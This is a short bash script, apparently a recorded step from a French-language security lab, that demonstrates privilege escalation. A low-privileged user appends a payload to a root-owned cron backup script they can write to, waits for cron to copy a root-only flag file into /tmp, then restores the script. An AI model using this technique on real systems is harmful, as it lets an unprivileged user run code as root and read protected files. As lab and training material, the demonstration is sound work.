#!/bin/bash
# Capture 05 — voie 4 : script de sauvegarde appartenant à stagiaire exécuté par root via cron.
set -uo pipefail
printf '\033[?25l'
echo
echo
echo '=== 12-562 · Voie 4 : script cron modifiable execute par root ==='
runuser -u stagiaire -- bash -s <<'STAG' 2>&1
echo "Avant  : $(id)"
echo "Cron   : $(grep -v '^$' /etc/cron.d/soc-backup)"
echo "Script : $(stat -c '%A %U:%G %n' /opt/soc-tools/backup.sh)"
rm -f /tmp/soc-cron-flag2.txt
cat >> /opt/soc-tools/backup.sh <<'PAYLOAD'
cp /root/flag-soc.txt /tmp/soc-cron-flag2.txt
chmod 644 /tmp/soc-cron-flag2.txt
PAYLOAD
echo
echo "Payload ajoute a $(date +%H:%M:%S) ; attente du passage cron root..."
for i in $(seq 1 75); do
  [ -f /tmp/soc-cron-flag2.txt ] && break
  sleep 1
done
echo "Fichier cree par root : $(stat -c '%A %U:%G %n' /tmp/soc-cron-flag2.txt 2>&1)"
echo "Drapeau lu           : $(cat /tmp/soc-cron-flag2.txt 2>&1)"
echo "Dernier log cron     : $(tail -1 /var/log/soc-backup.log)"
sed -i '/soc-cron-flag2/d' /opt/soc-tools/backup.sh
echo "Script restaure      : $(sha256sum /opt/soc-tools/backup.sh | cut -c1-16)…"
STAG
